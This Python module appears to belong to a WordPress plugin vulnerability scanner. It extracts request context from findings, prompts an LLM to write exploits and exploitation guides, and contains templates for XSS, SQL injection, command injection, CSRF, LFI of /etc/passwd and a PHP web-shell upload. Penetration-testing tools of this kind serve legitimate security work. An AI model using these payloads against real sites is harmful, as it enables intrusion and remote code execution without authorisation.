#!/usr/bin/env python3
"""
Smart PoC Generator
Generates Proof-of-Concept (PoC) exploits for verified vulnerabilities
using dynamic context extraction and intelligent code generation.
"""

import logging
import re
import json
import time
from pathlib import Path
from typing import Dict, List, Any, Optional, Tuple

logger = logging.getLogger(__name__)

class ContextExtractor:
    """
    Extracts context from vulnerability findings to build accurate exploits.
    """
    
    def extract(self, finding: Dict[str, Any]) -> Dict[str, Any]:
        code = finding.get('code', '')
        description = finding.get('description', '')
        
        context = {
            'param': 'id',
            'method': 'GET',
            'action': None,
            'nonce': None,
            'url_path': '/wp-admin/admin-ajax.php',
            'auth_required': True
        }
        
        # 1. Extract Parameter
        # Look for $_GET['param'], $_POST['param'], $_REQUEST['param']
        param_match = re.search(r"\$_(GET|POST|REQUEST)\[['\"]([^'\"]+)['\"]\]", code)
        if param_match:
            context['param'] = param_match.group(2)
            if param_match.group(1) == 'POST':
                context['method'] = 'POST'
        
        # 2. Extract AJAX Action
        # Look for add_action('wp_ajax_action', ...) or check_ajax_referer('action')
        action_match = re.search(r"['\"]wp_ajax_([^'\"]+)['\"]", code)
        if not action_match:
             action_match = re.search(r"check_ajax_referer\s*\(\s*['\"]([^'\"]+)['\"]", code)
        
        if action_match:
            context['action'] = action_match.group(1)
            context['url_path'] = '/wp-admin/admin-ajax.php'
            
        # 3. Extract Nonce
        # Look for check_admin_referer('action', 'nonce_name') or wp_verify_nonce($nonce, 'action')
        nonce_match = re.search(r"check_admin_referer\s*\(\s*['\"][^'\"]*['\"]\s*,\s*['\"]([^'\"]+)['\"]", code)
        if not nonce_match:
            # Try to find the variable name used in wp_verify_nonce
            verify_match = re.search(r"wp_verify_nonce\s*\(\s*\$_(?:GET|POST|REQUEST)\[['\"]([^'\"]+)['\"]\]", code)
            if verify_match:
                context['nonce'] = verify_match.group(1)
        else:
            context['nonce'] = nonce_match.group(1)
            
        # 4. Determine URL Path (Heuristic)
        if 'admin-post.php' in code:
            context['url_path'] = '/wp-admin/admin-post.php'
        elif 'rest_route' in code or 'register_rest_route' in code:
            # Try to extract namespace and route
            route_match = re.search(r"register_rest_route\s*\(\s*['\"]([^'\"]+)['\"]\s*,\s*['\"]([^'\"]+)['\"]", code)
            if route_match:
                context['url_path'] = f"/wp-json/{route_match.group(1)}/{route_match.group(2)}"
        
        # 5. Check for Public Access (nopriv)
        if 'wp_ajax_nopriv_' in code:
            context['auth_required'] = False
            
        return context

class SmartPoCGenerator:
    """
    Generates functional PoC scripts for vulnerabilities.
    """
    
    def __init__(self, config: Dict[str, Any] = None):
        self.extractor = ContextExtractor()
        self.config = config or {}
        
        # Try to initialize LLM exploit generator if enabled
        self.llm_enabled = self.config.get('exploits', {}).get('llm_powered', False)
        self.llm_generator = None
        
        # Circuit breaker: disable LLM after too many consecutive failures
        self.llm_failure_count = 0
        self.llm_max_failures = 5  # Disable LLM after 5 consecutive failures
        self.llm_circuit_open = False
        
        if self.llm_enabled:
            try:
                from .llm_exploit_generator import LLMExploitGenerator
                self.llm_generator = LLMExploitGenerator(self.config)
                logger.info("[SmartPoC] LLM exploit generator initialized")
            except Exception as e:
                logger.warning(f"[SmartPoC] Could not initialize LLM generator: {e}")
                self.llm_enabled = False
                self.llm_circuit_open = True
        
    def generate_batch_exploits(self, findings: List[Dict[str, Any]], metadata: Dict[str, Any], output_dir: Path) -> None:
        """
        Generate exploits for a batch of findings with optional LLM enhancement.
        """
        import time
        
        detail_level = self.config.get('exploits', {}).get('detail_level', 'detailed')
        include_guides = self.config.get('exploits', {}).get('include_exploitation_steps', True)
        
        # Rate limiting: delay between findings to avoid overwhelming Ollama
        # Increased default delay to ensure Ollama can handle requests
        delay_between_findings = self.config.get('exploits', {}).get('delay_between_findings', 15.0)
        
        logger.info(f"[SmartPoC] Processing {len(findings)} findings with {delay_between_findings}s delay between each")
        logger.info("[SmartPoC] STRICT MODE: Only generating context-aware LLM exploits (no template fallback)")
        
        # Progress tracking
        successful = 0
        failed = 0
        
        for i, finding in enumerate(findings):
            # Add delay between findings (except first one) to avoid overwhelming Ollama
            if i > 0:
                logger.info(f"[SmartPoC] [{i}/{len(findings)}] Waiting {delay_between_findings}s before processing next finding...")
                time.sleep(delay_between_findings)
            
            logger.info(f"[SmartPoC] [{i+1}/{len(findings)}] Processing: {finding.get('type', 'Unknown')} in {finding.get('plugin', 'Unknown')}")
            
            # Generate exploit code (now returns exploit_code, context tuple)
            exploit_code, context = self.generate_exploit(finding, metadata)
            if not exploit_code:
                failed += 1
                logger.warning(f"[SmartPoC] [{i+1}/{len(findings)}] Failed to generate exploit")
                # Still continue to save context if available (for comprehensive mode)
                if not context:
                    continue
            else:
                successful += 1
            
            # Progress update every 10 findings
            if (i + 1) % 10 == 0:
                logger.info(f"[SmartPoC] Progress: {i+1}/{len(findings)} processed | Success: {successful} | Failed: {failed}")
            
            # Skip if no exploit code (but context might still be available)
            if not exploit_code:
                continue
            
            vuln_type = finding.get('type', 'vuln').replace(' ', '_').lower()
            vuln_type = re.sub(r'[^a-z0-9_]', '', vuln_type)
            
            # Create subdirectory for comprehensive output
            if detail_level == 'comprehensive':
                exploit_dir = output_dir / f"{vuln_type}_{i}"
                exploit_dir.mkdir(parents=True, exist_ok=True)
                exploit_filename = exploit_dir / "exploit.py"
            else:
                exploit_dir = output_dir
                exploit_filename = output_dir / f"exploit_{vuln_type}_{i}.py"
            
            try:
                # Save main exploit
                exploit_filename.write_text(exploit_code, encoding='utf-8')
                logger.info(f"[SmartPoC] Generated {exploit_filename.name}")
                
                # Generate additional artifacts if comprehensive
                # OPTIMIZATION: Use cached context from generate_exploit() instead of re-extracting
                if detail_level == 'comprehensive' and context:
                    # Save context analysis (using cached context)
                    context_file = exploit_dir / "CONTEXT_ANALYSIS.json"
                    context_file.write_text(json.dumps(context, indent=2), encoding='utf-8')
                    
                    # Generate exploitation guide
                    if include_guides and self.llm_generator:  # BUG-19 FIX: Guard for llm_generator
                        guide = self.llm_generator.generate_exploitation_guide(finding, context, exploit_code)
                        guide_file = exploit_dir / "EXPLOITATION_GUIDE.md"
                        guide_file.write_text(guide, encoding='utf-8')
                        logger.info(f"[SmartPoC] Generated exploitation guide for {vuln_type}_{i}")
                    
                    # Save payloads
                    if context.get('specific_payloads'):
                        payloads_file = exploit_dir / "PAYLOADS.txt"
                        payloads_content = f"""# Recommended Payloads for {finding.get('type', 'Unknown')}

Plugin: {finding.get('plugin', 'Unknown')}
Vulnerability: {finding.get('type', 'Unknown')}

## Context-Specific Payloads:
"""
                        for j, payload in enumerate(context.get('specific_payloads', []), 1):
                            payloads_content += f"\n{j}. {payload}\n"
                        
                        payloads_file.write_text(payloads_content, encoding='utf-8')
                    
            except Exception as e:
                logger.error(f"[SmartPoC] Failed to write exploit artifacts: {e}")
        
        # Final statistics
        logger.info("="*70)
        logger.info(f"[SmartPoC] EXPLOIT GENERATION COMPLETE")
        logger.info(f"[SmartPoC] Total: {len(findings)} | Success: {successful} | Failed: {failed}")
        logger.info(f"[SmartPoC] Success rate: {(successful/len(findings)*100):.1f}%" if findings else "N/A")
        logger.info("="*70)
        
    def generate_exploit(self, finding: Dict[str, Any], metadata: Dict[str, Any]) -> Tuple[Optional[str], Optional[Dict[str, Any]]]:
        """
        Generate a single context-aware exploit using LLM.
        STRICT REQUIREMENT: Must use LLM for context-aware generation, no template fallback.
        
        Returns:
            Tuple of (exploit_code, context) - context is cached to avoid re-extraction
        """
        # STRICT REQUIREMENT: Only use LLM, no template fallback
        if not self.llm_enabled or not self.llm_generator:
            logger.error("[SmartPoC] LLM is required for context-aware exploit generation but is not available")
            return None, None
        
        # Check circuit breaker - if open, we still try but log warning
        if self.llm_circuit_open:
            logger.warning("[SmartPoC] LLM circuit breaker is open, but attempting LLM generation anyway (strict requirement)")
        
        # OPTIMIZATION: Extract context ONCE before retry loop (context doesn't change)
        logger.info("[SmartPoC] Extracting context (once, will be reused for all attempts)")
        context = self.llm_generator.extract_context_with_llm(finding)
        if not context:
            logger.error("[SmartPoC] Failed to extract context - cannot generate exploit")
            return None, None
        
        logger.info(f"[SmartPoC] Context extracted successfully, generating exploit code")
        
        # Retry logic for exploit code generation only (context is already cached)
        max_attempts = 2  # Reduced from 3 to 2 (optimization)
        for attempt in range(max_attempts):
            try:
                logger.info(f"[SmartPoC] Generating exploit code (attempt {attempt + 1}/{max_attempts})")
                
                # Generate exploit code using LLM (reuse cached context)
                exploit_code = self.llm_generator.generate_exploit_code(finding, context)
                if exploit_code and len(exploit_code) > 100:  # Validate minimum length
                    # Success - reset failure count
                    self.llm_failure_count = 0
                    if self.llm_circuit_open:
                        # Close circuit breaker on success
                        self.llm_circuit_open = False
                        logger.info("[SmartPoC] LLM circuit breaker closed after successful generation")
                    logger.info(f"[SmartPoC] Successfully generated context-aware exploit ({len(exploit_code)} chars)")
                    return exploit_code, context  # Return both exploit and context
                else:
                    logger.warning(f"[SmartPoC] LLM generated invalid/empty exploit code (attempt {attempt + 1})")
                    if attempt < max_attempts - 1:
                        time.sleep(15.0)  # Wait before retry
                        continue
                    else:
                        logger.error("[SmartPoC] Failed to generate valid exploit code after all attempts")
                        return None, context  # Return context even on failure (for comprehensive mode)
                        
            except Exception as e:
                logger.error(f"[SmartPoC] LLM generation error (attempt {attempt + 1}): {e}")
                self.llm_failure_count += 1
                
                # Open circuit breaker if too many failures (but still try)
                if self.llm_failure_count >= self.llm_max_failures and not self.llm_circuit_open:
                    self.llm_circuit_open = True
                    logger.warning(f"[SmartPoC] LLM circuit breaker opened after {self.llm_failure_count} failures")
                
                if attempt < max_attempts - 1:
                    time.sleep(15.0)  # Wait before retry
                    continue
                else:
                    logger.error("[SmartPoC] Failed to generate exploit after all attempts")
                    return None, context  # Return context even on failure
        
        # If we get here, all attempts failed
        logger.error("[SmartPoC] CRITICAL: Failed to generate context-aware exploit after all retries")
        return None, context  # Return context even on failure


    def _generate_xss_exploit(self, ctx: Dict[str, Any]) -> str:
        data_dict = f"{{ '{ctx['param']}': payload }}"
        if ctx['action']:
            data_dict = f"{{ 'action': '{ctx['action']}', '{ctx['param']}': payload }}"
        if ctx['nonce']:
            data_dict = data_dict[:-2] + f", '{ctx['nonce']}': 'NONCE_HERE' }}"

        return f"""import requests
import sys

# Target Configuration
TARGET_URL = "http://localhost{ctx['url_path']}"
# {'Authentication required' if ctx['auth_required'] else 'No authentication required'}

def exploit(url):
    print(f"[*] Testing Reflected XSS on {{url}}")
    
    payload = "<script>alert(document.domain)</script>"
    
    # Parameters
    params = {data_dict}
    
    try:
        # Send request
        {'response = requests.post(url, data=params)' if ctx['method'] == 'POST' else 'response = requests.get(url, params=params)'}
        
        if payload in response.text:
            print("[+] Vulnerable! Payload reflected in response.")
            print(f"[*] Check: {{response.url}}")
        else:
            print("[-] Payload not found. Might be sanitized or encoded.")
            
    except Exception as e:
        print(f"[!] Error: {{e}}")

if __name__ == "__main__":
    exploit(TARGET_URL)
"""

    def _generate_sqli_exploit(self, ctx: Dict[str, Any]) -> str:
        data_dict = f"{{ '{ctx['param']}': payload }}"
        if ctx['action']:
            data_dict = f"{{ 'action': '{ctx['action']}', '{ctx['param']}': payload }}"
        if ctx['nonce']:
            data_dict = data_dict[:-2] + f", '{ctx['nonce']}': 'NONCE_HERE' }}"

        return f"""import requests
import time

# Target Configuration
TARGET_URL = "http://localhost{ctx['url_path']}"

def exploit(url):
    print(f"[*] Testing Blind SQL Injection on {{url}}")
    
    # Time-based payload (MySQL)
    payload = "1 OR SLEEP(5)"
    
    # Parameters
    params = {data_dict}
    
    try:
        start_time = time.time()
        
        # Send request
        {'response = requests.post(url, data=params)' if ctx['method'] == 'POST' else 'response = requests.get(url, params=params)'}
        
        elapsed = time.time() - start_time
        print(f"[*] Request took {{elapsed:.2f}}s")
        
        if elapsed > 5:
            print("[+] Vulnerable! Response delayed by SLEEP payload.")
        else:
            print("[-] No significant delay detected.")
            
    except Exception as e:
        print(f"[!] Error: {{e}}")

if __name__ == "__main__":
    exploit(TARGET_URL)
"""

    def _generate_rce_exploit(self, ctx: Dict[str, Any]) -> str:
        data_dict = f"{{ '{ctx['param']}': payload }}"
        if ctx['action']:
            data_dict = f"{{ 'action': '{ctx['action']}', '{ctx['param']}': payload }}"

        return f"""import requests

# Target Configuration
TARGET_URL = "http://localhost{ctx['url_path']}"

def exploit(url):
    print(f"[*] Testing RCE on {{url}}")
    
    # Command to execute
    cmd = "id"
    payload = f"; {{cmd}}; #"
    
    # Parameters
    params = {data_dict}
    
    try:
        # Send request
        {'response = requests.post(url, data=params)' if ctx['method'] == 'POST' else 'response = requests.get(url, params=params)'}
        
        print("[*] Response Output:")
        print("-" * 40)
        print(response.text[:500])
        print("-" * 40)
        
        if "uid=" in response.text:
            print("[+] Vulnerable! Command output found.")
            
    except Exception as e:
        print(f"[!] Error: {{e}}")

if __name__ == "__main__":
    exploit(TARGET_URL)
"""

    def _generate_csrf_exploit(self, ctx: Dict[str, Any]) -> str:
        # CSRF is usually an HTML form
        inputs = f'<input type="hidden" name="{ctx["param"]}" value="malicious_value" />'
        if ctx['action']:
            inputs += f'\n      <input type="hidden" name="action" value="{ctx["action"]}" />'
            
        return f"""<!-- CSRF Proof of Concept -->
<!-- Target: http://localhost{ctx['url_path']} -->
<html>
  <body>
    <h1>CSRF Exploit</h1>
    <script>history.pushState('', '', '/')</script>
    <form action="http://localhost{ctx['url_path']}" method="POST">
      {inputs}
      <input type="submit" value="Submit Request" />
    </form>
    <script>
      document.forms[0].submit();
    </script>
  </body>
</html>
"""

    def _generate_upload_exploit(self, ctx: Dict[str, Any]) -> str:
        data_dict = "{}"
        if ctx['action']:
            data_dict = f"{{ 'action': '{ctx['action']}' }}"
        if ctx['nonce']:
            data_dict = data_dict[:-1] + f", '{ctx['nonce']}': 'NONCE_HERE' }}"

        return f"""import requests

# Target Configuration
TARGET_URL = "http://localhost{ctx['url_path']}"

def exploit(url):
    print(f"[*] Testing Arbitrary File Upload on {{url}}")
    
    # Malicious file
    files = {{
        '{ctx['param']}': ('shell.php', '<?php system($_GET["cmd"]); ?>', 'application/x-php')
    }}
    
    # Extra parameters
    data = {data_dict}
    
    try:
        response = requests.post(url, files=files, data=data)
        
        if response.status_code == 200:
            print("[+] Upload request sent successfully.")
            print("[*] Check standard upload paths (e.g., /wp-content/uploads/...) for shell.php")
        else:
            print(f"[-] Upload failed with status {{response.status_code}}")
            
    except Exception as e:
        print(f"[!] Error: {{e}}")

if __name__ == "__main__":
    exploit(TARGET_URL)
"""

    def _generate_lfi_exploit(self, ctx: Dict[str, Any]) -> str:
        data_dict = f"{{ '{ctx['param']}': payload }}"
        if ctx['action']:
            data_dict = f"{{ 'action': '{ctx['action']}', '{ctx['param']}': payload }}"

        return f"""import requests

# Target Configuration
TARGET_URL = "http://localhost{ctx['url_path']}"

def exploit(url):
    print(f"[*] Testing Local File Inclusion on {{url}}")
    
    # Payload to read /etc/passwd
    payload = "../../../../../../../../../../../../../etc/passwd"
    
    # Parameters
    params = {data_dict}
    
    try:
        # Send request
        {'response = requests.post(url, data=params)' if ctx['method'] == 'POST' else 'response = requests.get(url, params=params)'}
        
        if "root:x:0:0" in response.text:
            print("[+] Vulnerable! /etc/passwd content found.")
            print(response.text[:200])
        else:
            print("[-] /etc/passwd not found in response.")
            
    except Exception as e:
        print(f"[!] Error: {{e}}")

if __name__ == "__main__":
    exploit(TARGET_URL)
"""
    
    def _generate_generic_exploit(self, ctx: Dict[str, Any], vuln_type: str) -> str:
        """Generate a generic exploit template for unknown vulnerability types"""
        data_dict = f"{{ '{ctx['param']}': payload }}"
        if ctx['action']:
            data_dict = f"{{ 'action': '{ctx['action']}', '{ctx['param']}': payload }}"
        if ctx['nonce']:
            data_dict = data_dict[:-2] + f", '{ctx['nonce']}': 'NONCE_HERE' }}"

        return f"""#!/usr/bin/env python3
\"\"\"
Generic Exploit for {vuln_type}
Generated by WPScanner
\"\"\"

import requests
import sys

# Target Configuration
TARGET_URL = "http://localhost{ctx['url_path']}"
# {'Authentication required' if ctx['auth_required'] else 'No authentication required'}

def exploit(url):
    print(f"[*] Testing {vuln_type} vulnerability on {{url}}")
    
    # Generic payload - customize based on vulnerability type
    payload = "test_payload"
    
    # Parameters
    params = {data_dict}
    
    try:
        # Send request
        {'response = requests.post(url, data=params, timeout=30)' if ctx['method'] == 'POST' else 'response = requests.get(url, params=params, timeout=30)'}
        
        print(f"[*] Status Code: {{response.status_code}}")
        print(f"[*] Response Length: {{len(response.text)}} bytes")
        
        # Check response
        if response.status_code == 200:
            print("[+] Request successful")
            print(f"[*] Response preview:\\n{{response.text[:500]}}")
        else:
            print(f"[-] Request failed with status {{response.status_code}}")
            
    except Exception as e:
        print(f"[!] Error: {{e}}")

if __name__ == "__main__":
    if len(sys.argv) > 1:
        TARGET_URL = sys.argv[1]
    exploit(TARGET_URL)
"""
